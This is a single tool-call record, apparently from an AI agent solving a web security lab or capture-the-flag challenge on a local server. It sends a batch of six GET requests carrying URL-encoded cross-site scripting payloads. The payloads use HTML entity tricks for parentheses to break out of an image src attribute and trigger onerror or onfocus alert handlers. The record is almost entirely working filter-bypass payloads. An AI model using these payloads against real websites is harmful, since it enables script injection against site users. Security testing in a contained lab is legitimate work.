# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, HTML entity bypass for parentheses to break src attribute and trigger onerror","directly_call_identifier":"xss_entity_bypass_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32833","concurrent":6,"delay-seconds":0,"https":"auto","max-body-size":4096,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_avgF|\u003e\n/page?name=x%22%20onerror%3Dalert%26%2340%3B%27XSS%27%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26%2340%3BXSS%26%2341%3B\n/page?name=x%22%20onerror%3Dalert%26lpar%3B%27XSS%27%26rpar%3B\n/page?name=%26%2340%3Btest%26%2341%3B\n/page?name=x%22%20onfocus%3Dalert%26%2340%3B%27XSS%27%26%2341%3B%20autofocus%3D%22\n/page?name=x%22%20onerror%3D%22alert%26%2340%3B%27XSS%27%26%2341%3B%22\n\u003c|TOOL_PARAM_paths_END_avgF|\u003e","redirect-times":0,"timeout":10}}
```

